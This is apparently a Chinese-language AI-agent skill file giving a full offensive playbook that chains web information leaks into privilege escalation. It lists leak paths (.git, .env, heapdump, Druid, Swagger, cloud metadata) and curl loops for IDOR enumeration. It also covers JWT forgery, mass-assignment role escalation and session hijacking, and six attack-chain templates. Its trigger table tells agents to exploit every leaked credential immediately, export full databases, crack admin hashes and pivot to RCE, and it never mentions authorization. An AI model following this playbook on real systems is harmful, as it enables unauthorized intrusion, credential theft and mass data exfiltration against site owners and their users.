---
skill: info-leak-to-privesc-chain
name: info-leak-to-privesc-chain
description: 信息泄露→越权→提权完整链 v1.0 — 泄露类型全矩阵(.git/.env/备份/Swagger/错误页/Debug/JS源码/注释/响应头)+从泄露提取用户ID/Token/JWT/密码/AK/SK/API端点/内网IP+IDOR越权+水平→垂直链+完整攻击链模板+自动触发信号表
metadata:
  type: project
  originSessionId: audit-2026-06-chain
---

# Info-Leak-to-PrivEsc v1.0 — 信息泄露→越权→提权完整链

## 触发条件
- 任何可访问的敏感文件/端点/配置泄露
- API响应含用户ID/角色/权限/JWT/Token
- 多角色/多用户系统(注册普通账号即可对比)
- 管理后台/运营后台/运维平台

## 核心攻击模型

```
[信息泄露] → [凭证/标识提取] → [IDOR越权] → [水平→垂直] → [系统配置/提权]
      ↑              ↑               ↑              ↑              ↑
  发现入口        提取目标        水平遍历       垂直升级       最终目标
```

---

## 一、信息泄露全矩阵 (11大类)

### 1.1 源码仓库泄露
```
检测: /.git/HEAD /.git/config /.svn/entries /.svn/wc.db /.hg/
工具: git-dumper, GitHacker, githack, svn-extractor, dvcs-ripper
提取: 硬编码密码/AK/SK/API Key/数据库连接/JWT密钥/内部端点
      git log -p → 历史版本中的敏感文件
      git stash → 临时存储的敏感信息
      .gitignore → 哪些文件被隐藏
```

### 1.2 环境/配置文件泄露
```
检测: /.env /.env.prod /.env.dev /.env.local
      /appsettings.json /web.config /application.properties
      /config/database.php /config.yml /settings.py
      /db.properties /jdbc.properties /config.json
提取: DB_HOST/DB_USERNAME/DB_PASSWORD
      REDIS_HOST/AWS_ACCESS_KEY_ID/AWS_SECRET_ACCESS_KEY
      JWT_SECRET/APP_SECRET/ENCRYPTION_KEY
      MAIL_HOST/MAIL_USERNAME/MAIL_PASSWORD
```

### 1.3 备份文件泄露
```
检测: {path}.bak {path}.old {path}.swp {path}~ {path}.save
      {path}.zip {path}.tar.gz {path}.sql {path}.7z {path}.rar
      /backup/ /bak/ /sql/ /db_backup/
提取: 全量数据库导出(含用户表/密码hash)
      完整源码(含所有硬编码密钥)
```

### 1.4 API文档泄露
```
检测: /swagger-ui.html /v2/api-docs /v3/api-docs
      /swagger-resources /doc.html /api/doc
      /redoc /openapi.json /api/schema/
      /graphql?query={__schema{types{name}}}
提取: 全量端点列表+请求参数+认证方式+返回结构
      未认证端点→直接测试
      含user_id/order_id的端点→IDOR批量
```

### 1.5 调试端点泄露
```
检测: /actuator /actuator/env /actuator/heapdump
      /actuator/mappings /actuator/beans /actuator/configprops
      /druid/index.html /druid/websession.html
      /phpinfo.php /info /debug /trace /status /health
      /__debug__/ (Django Debug Toolbar)
提取: heapdump→所有运行时对象(密码/Token/AK/SK/数据库连接)
      env→环境变量中的密钥
      mappings→所有路由(含未公开内部端点)
      druid websession→活跃Session直接复用
```

### 1.6 错误页面泄露
```
检测: ?id=abc (类型错误) ?page=-1 (范围错误)
      ?format=xml (格式错误) ?debug=true (调试模式)
      POST非法JSON → HTTP 400 Stack Trace
      发送超大参数 → HTTP 500 详细错误
提取: 完整Stack Trace→框架版本+路径+代码片段
      数据库连接信息→DB类型+表名+字段
      文件路径→目录结构+操作系统类型
      框架版本→对应CVE匹配
```

### 1.7 JS源码泄露
```
检测: 所有<script src>下载+Sourcemap恢复(.map)
      Webpack chunk递归(vendor/app/chunk-xxx)
      JS注释中的隐藏信息
提取: API端点/baseURL/axios配置
      JWT密钥/加密密钥/Sign签名算法
      隐藏路由/管理路径/内部系统名称
      OAuth client_id+secret/微信AppID+AppSecret
      AK/SK/云存储URL/数据库连接串
      内网IP/内网域名/开发环境地址
```

### 1.8 HTML注释泄露
```
检测: 查看页面源代码+所有HTML注释(<!-- -->)
提取: 开发者备注: TODO/FIXME/HACK/XXX
      隐藏链接: <!-- 管理员入口: /admin/super/panel -->
      调试信息: <!-- user_id=123, role=admin -->
      版本信息: <!-- v3.2.1-beta -->
      凭据信息: <!-- password: test123 -->
```

### 1.9 响应头泄露
```
检测: Server/X-Powered-By/X-AspNet-Version
      X-Runtime/X-Version/X-Generator
      Via/X-Cache/X-Proxy-Cache
      Set-Cookie (HttpOnly/Secure/SameSite缺失)
      WWW-Authenticate / Link / Alternate-Protocol
提取: 框架版本→对应CVE
      代理类型→缓存投毒/走私攻击
      Server头→操作系统+Web服务器版本
      X-Runtime→Ruby on Rails版本
```

### 1.10 云元数据/STS泄露
```
检测: SSRF参数(callback/url/file/webhook/redirect/preview)
      Blind SSRF (Collaborator/example.com)
提取: AWS: <IP>/latest/meta-data/iam/security-credentials/
      阿里云: <IP>/latest/meta-data/ram/security-credentials/
      腾讯云: example.com/latest/meta-data/cam/
      华为云: <IP>/openstack/latest/securitykey
      提取临时STS凭据 → 云资源枚举(COS/S3/OSS/ECS)
```

### 1.11 日志文件泄露
```
检测: /logs/access.log /logs/error.log /logs/debug.log
      /logs/app.log /logs/trace.log /logs/console.log
      /runtime/logs/ /storage/logs/ /var/log/
提取: 用户访问记录→活跃Session/Token
      错误日志→SQL语句/堆栈信息/文件路径
      DEBUG日志→变量值/参数/请求体
      访问日志→API调用模式/管理路径
```

---

## 二、从泄露信息提取目标 (9类)

| 泄露类型 | 提取目标 | 提取方式 |
|---------|---------|---------|
| 硬编码密码 | 数据库/邮箱/SSH/Redis密码 | grep password/passwd/pwd/secret |
| AK/SK/Key | AWS/阿里云/腾讯云/华为云密钥 | 正则AKIA/LTAI/sk-/SG./AKID |
| JWT/Token | 用户Token/JWT/API Key | 正则eyJ/header.Authorization |
| API端点 | GET/POST/DELETE/PUT端点 | 正则/api/ /v1/ /rest/ /action/ |
| 内网IP | 10.x/172.x/192.168.x | 正则IP模式 |
| 数据库连接 | JDBC/ORM/Mongo连接串 | grep jdbc/mongodb:///postgres:///redis:// |
| Session/Token | 活跃用户Session/临时Token | Set-Cookie/响应体token字段 |
| 用户ID/Role | 用户编号/角色标识 | 正则userId/roleId/uid/type |
| 加密密钥 | AES/DES/RSA/SM密钥 | grep key/iv/secret/publicKey/privateKey |

---

## 三、IDOR越权全矩阵 (5种)

### 3.1 数字ID遍历 (最基础)
```bash
# 直接替换
/api/user/123 → /api/user/456
/api/order?userId=1001 → userId=1002

# 批量自动化
for i in $(seq 1 1000); do
  curl -s -b "session=xxx" "https://example.com/api/user/$i" | jq '.data'
done
```

### 3.2 Base64编码ID
```bash
# 发现 /api/user/MTIz (MTIz=base64(123))
echo "MTIz" | base64 -d → 123

# 遍历
for i in $(seq 1 100); do
  id=$(echo -n "$i" | base64)
  curl -s "https://example.com/api/user/$id"
done

# 注意: URL-safe base64 (+/→-_, 去掉末尾=)
```

### 3.3 UUID可预测/固定规律
```bash
# UUID版本检测 (v1基于时间戳+MAC, 可预测)
# v4随机, v5基于命名空间+名字哈希

# v1 UUID预测工具
python -c "
import uuid
# 从已知UUID提取时间戳和MAC
# 预测下一个UUID
"
```

### 3.4 JWT伪造/参数篡改
```bash
# 已泄露JWT Secret: 伪造任意user_id/role
# alg:none攻击 → 删签名校验
# 密钥混淆: 用RSA公钥当HS256密钥

# JWT中IDOR
# {"sub":"user123","role":"user"} → {"sub":"admin","role":"admin"}
```

### 3.5 HTTP方法/Header级IDOR
```bash
# POST需要鉴权, GET不需要
curl -s "https://example.com/api/admin/users"          # 401
curl -s -X GET "https://example.com/api/admin/users"    # 200 (方法降级)

# Header鉴权绕过
curl -s "https://example.com/api/admin"                # 401
curl -s -H "X-Forwarded-For: <IP>" "https://example.com/api/admin"  # 200

# 参数隐藏越权
curl -s -X POST "https://example.com/api/order" \
  -d '{"item":"A","price":100,"userId":1001}'          # 正常
curl -s -X POST "https://example.com/api/order" \
  -d '{"item":"A","price":100,"userId":1002}'          # 越权下单
```

---

## 四、水平→垂直越权链

### 4.1 水平越权 (相同角色访问其他用户数据)
```bash
# 发现 普通用户能访问自己资料
# /api/profile → 返回 {"id": 1001, "name": "user1", "role": "user"}

# 水平遍历 1002-1100
/api/profile?id=1002 → 能看到 user2 的资料 (水平越权)
/api/profile?id=1003 → user3 ...

# 水平→信息收集
# 从水平遍历中提取:
# - 用户名/手机/邮箱 → 爆破字典
# - 角色/权限 → 寻找高权限账号
# - Token/Session → 直接复用
```

### 4.2 垂直越权 (低权限→高权限)
```bash
# 方法1: 参数覆盖
/api/user/update → POST {"role": "user"} → {"role": "admin"}
/api/user/register → POST {"username":"hack","roleId":1}  # Mass Assignment

# 方法2: ID链推测
# 水平遍历发现 userId=1001 role=user
# userId=1 role=admin → 垂直越权
curl -s "https://example.com/api/user/1" → admin数据

# 方法3: 响应篡改
# 登录返回  {"id":1001,"role":"user"}
# 篡改为  {"id":1001,"role":"admin"}
# 前端接收到admin角色 → 显示管理功能

# 方法4: Session复用
# 普通用户session + 管理端API
curl -s -b "session=USER_SESSION" "https://example.com/admin/dashboard"
# 看是否共用Session验证
```

### 4.3 ISM (Insecure Direct Method/Function Reference)
```bash
# 方法/功能ID替换
/api/function?code=getUserInfo → getAdminConfig
/admin?_method=GET → POST  (方法篡改)

# 批量功能发现
# 从JS中提取所有动作名: getUser, getOrder, deleteUser, adminConfig
# 逐个测试
```

---

## 五、完整攻击链模板 (6条)

### 链1: 源码/配置文件泄露 → 数据库密码 → 用户表导出 → 管理员Hash破解 → 登录
```
信号: /.git /.env /backup.zip → 可读
步骤:
  1. 下载完整源码/配置/备份
  2. grep搜索数据库连接: jdbc|mysql|pgsql|mongo|redis|database
  3. 提取 DB_HOST/DB_PORT/DB_USER/DB_PASS
  4. 连接数据库 → users表 → admin hash
  5. hash破解 → 登录后台 → 全系统管理
工具: git-dumper, grep, mysql/pgsql client, hashcat/john
优先级: T-0 (发现即执行)
```

### 链2: Heapdump → 活跃Session → 直接复用 → 后台接管
```
信号: /actuator/heapdump /heapdump → 可下载
步骤:
  1. 下载heapdump
  2. JDumpSpider自动提取: Session ID/Cookie/Token
  3. 在Burp中替换当前Session为管理员Session
  4. 验证是否能直接访问后台(无需登录)
  5. 如成功: 全量数据导出
工具: JDumpSpider, MAT, Burp Repeater
优先级: T-0 (秒级利用)
```

### 链3: Druid未授权 → Session窃取 → 水平越权 → 垂直越权 → 系统配置
```
信号: /druid/index.html → 可访问
步骤:
  1. /druid/websession.html → 活跃Session列表
  2. 选最近活跃的管理员Session → 复制Cookie
  3. 用管理员Session测试水平越权(遍历其他用户的订单/数据)
  4. 用管理员Session测试垂直越权(访问系统配置/用户管理)
  5. 提取系统配置中的敏感信息(数据库密码/云密钥)
工具: 浏览器DevTools, Burp
优先级: T-0 (+Phase 0)
```

### 链4: Swagger/OpenAPI → 未认证API → IDOR批量 → 全量数据
```
信号: /swagger-ui.html /v2/api-docs → 可访问
步骤:
  1. 下载完整OpenAPI Schema (JSON)
  2. 过滤Authorization: null 的端点(无认证)
  3. 直接调用无认证API → 发现数据泄露
  4. 有认证API尝试: 删除Cookie/Authorization头/降级请求
  5. 发现含user_id/order_id参数 → 遍历脚本批量执行
  6. 数据全量导出 → 量化报告
工具: SwaggerHacker, jq, curl, Burp Intruder
优先级: Phase 0 (与fuzz并行)
```

### 链5: JS源码分析 → 隐藏API → 未授权访问 → 参数篡改 → 提权
```
信号: JS文件含baseURL/apiPrefix/axios/create/Authorization
步骤:
  1. 下载全量JS文件(含chunk/sourcemap)
  2. 提取所有/api/和/v1/等端点模式
  3. 发现内部端点: /api/internal/* /api/admin/*
  4. 无Cookie直接调用 → code:1+有data=未授权
  5. 发现后端支持的额外参数(从JS中JSON schema提取)
  6. 添加role=admin/is_superuser=true参数 → 提权
工具: LinkFinder, getJS, waybackurls, Chrome DevTools
优先级: T-0 → Phase 0 (发现即深入)
```

### 链6: 错误页信息泄露 → 框架版本 → CVE匹配 → 远程利用
```
信号: 非正常输入返回500/400含堆栈
步骤:
  1. 构造异常请求(?id=abc, ?page=-1, POST空Body)
  2. 从错误页提取: 框架名/版本号/路径/DB类型
  3. 匹配已知CVE: Spring Boot/Struts2/ThinkPHP/Laravel
  4. 用对应漏洞利用脚本 → RCE
  5. RCE后信息收集 → 提取配置/凭据 → 横向
工具: curl, searchsploit, nuclei, CVE匹配库
优先级: T-0 → 发现版本信息即开
```

---

## 六、自动触发信号表

| 信号 | 判定 | 下一步动作 | 优先级 |
|------|------|-----------|--------|
| /.git/HEAD → 200 | **源码泄露确认** | git-dumper全量下载 → git log -p搜索密码/AK/SK/JWT_KEY | T-0 |
| /.env → 200 | **环境配置泄露确认** | 提取DB/Redis/Mail/AWS全部凭据 | T-0 |
| /backup.zip → 200 | **备份泄露确认** | 下载解压 → 搜索sql/conf/password/key | T-0 |
| /swagger-ui.html → 200 | **API文档泄露确认** | 下载OpenAPI → 过滤未认证API → 批量IDOR | P0 |
| /actuator → 200 | **Actuator暴露确认** | 遍历所有actuator端点 → heapdump下载 → JDumpSpider | T-0 |
| /druid/index.html → 200 | **Druid未授权确认** | websession.html提取Session → 后台接管 | T-0 |
| heapdump可下载 | **运行时对象全泄露** | JDumpSpider提取所有字符串密码/Token/AK/SK | T-0 |
| response含"accessKeyId" | **云AK/SK泄露确认** | 无害验证(get-caller-identity) | T-0 |
| response含"eyJ" (JWT) | **JWT Token泄露** | jwt.io解码 → alg:none → 密钥爆破 → 伪造admin | P0 |
| response含"password"字段 | **密码明文泄露确认** | MD5破解→全账号撞库 | T-0 |
| response含"userId":数字 | **IDOR可测试** | 遍历±1000 → 水平越权检查 | P0 |
| response含"role":"user" | **角色可篡改** | 注册时追加role=admin / 响应篡改 | P0 |
| response含"sessionId" | **Session泄露** | 直接复用 → 跳过登录 → 检查权限 | T-0 |
| JS含"baseURL":"/api/" | **API端点发现** | 全量提取 → api-finder + 命名空间枚举 | T-0 |
| error页含"org.springframework" | **Spring框架确认** | 检测SpEL注入 → actuator全链 | T-0 |
| error页含"com.alibaba.druid" | **Druid确认** | 尝试/druid/遍历 → Session窃取 | T-0 |
| error页含"ThinkPHP" | **ThinkPHP确认** | 版本检测 → 对应CVE利用 | T-0 |
| Server: Apache/2.4.49 | **CVE-2021-41773** | 路径遍历→CGI RCE | T-0 |
| Server: nginx/1.xx | **可能存在路径穿越** | 测试../遍历 + CRLF + 缓存投毒 | P0 |
| X-Powered-By: example.com | **Windows/.NET确认** | ViewState反序列化 → web.config泄露 | P0 |
| Set-Cookie 无HttpOnly | **Cookie可通过JS读取** | XSS配合窃取Cookie → 会话劫持 | P0 |
| Set-Cookie 无Secure | **Cookie可通过HTTP泄露** | 中间人攻击 → Session窃取 | P0 |
| 注释含"TODO: 移除" | **开发遗留调试代码** | 搜索对应调试端点 | P0 |
| 注释含"password:" | **硬编码密码确认** | 立即提取 → 尝试登录 | T-0 |
| 注释含"api key:" | **API密钥泄露** | 无害验证 → 掩码写DB | T-0 |
| 注释含"user_id/role_id" | **隐藏参数发现** | 尝试追加到请求中 | P0 |

---

## 七、关键工具链

| 阶段 | 工具 | 命令 |
|------|------|------|
| 信息泄露检测 | curl + grep | `curl -sL -x :8080 target/.git/HEAD` |
| 源码泄露提取 | git-dumper | `git-dumper target/.git/ ./git_repo/` |
| Heapdump分析 | JDumpSpider | `java -jar JDumpSpider.jar heapdump.bin` |
| 备份文件分析 | unzip + grep | `zipinfo backup.zip; unzip backup.zip; grep -r "password" ./` |
| JS反混淆 | cobal/ast-hook | `node node_modules/@babel/cli/bin/babel.js` |
| API Schema提取 | Burp OpenAPI Parser | Burp → Import OpenAPI → Tree视图 |
| IDOR自动化 | Burp Autorize/AuthMatrix | 低权限Session → 高权限API → 自动对比 |
| 错误信息提取 | curl + 畸形参数 | 见上错误页面泄露章节 |
| 批量IDOR | Burp Intruder + custom脚本 | 遍历user_id/order_id参数 |
| Session复用 | Burp Repeater | 替换Cookie/Authorization头 |
| JWT分析 | jwt_tool | `python jwt_tool.py eyJ... -T` |
| 垂直越权检测 | Burp + Custom插件 | 自动添加role=admin/is_superuser=true |

---

## 八、实战检查清单

```
[ ] 所有已知端点加/.git /.env /backup.zip /swagger 等泄露检测后缀
[ ] 所有API响应grep含password/secret/key/token字段
[ ] 所有API响应grep含userId/roleId/orgId参数
[ ] 所有API响应检查Set-Cookie属性(HttpOnly/Secure/SameSite)
[ ] 所有页面HTML注释检查(<!-- -->)
[ ] 所有JS文件下载+Sourcemap恢复
[ ] 所有错误页面检查(500/400/403)
[ ] 所有响应头分析(Server/X-Powered-By/版本信息)
[ ] 登一个账号→观察API→找可遍历ID参数
[ ] 登两个账号(admin+user)→双人组对比→越权矩阵
[ ] 从泄露中提取的每种凭证→立即尝试利用
[ ] 每个水平越权发现的账号→检查能否垂直提权
```

**Why:** 审计发现信息泄露→越权→提权中间缺少"链"的概念。单独发现.git泄露或heapdump或Druid未授权时，经常只记录而不提取利用。IDOR测试往往只水平不垂直。本文件将12类信息泄露+5种IDOR+水平→垂直链整合为6条完整攻击链模板+28条自动触发信号。

**How to apply:**
1. 任何信息泄露发现→查"自动触发信号表"→按优先级执行对应链
2. 每条链遵循: 发现→提取→利用→扩大→提权 五步
3. 三套Agent: T-0发现泄露秒级提取, Phase 0批量IDOR, 第三套双人组自动越权对比
4. 配合 [[chain-attack-templates]] 链1-7信息泄露驱动链, 和 [[cross-skill-chain-trigger]] 链5/6/10

Related: [[pentest-complete-master]], [[vulnerability-chaining-master]], [[chain-attack-templates]], [[cross-skill-chain-trigger]], [[sensitive-file-leak-exploit-skill]], [[springboot-actuator-attack]], idor-broken-object-authorization
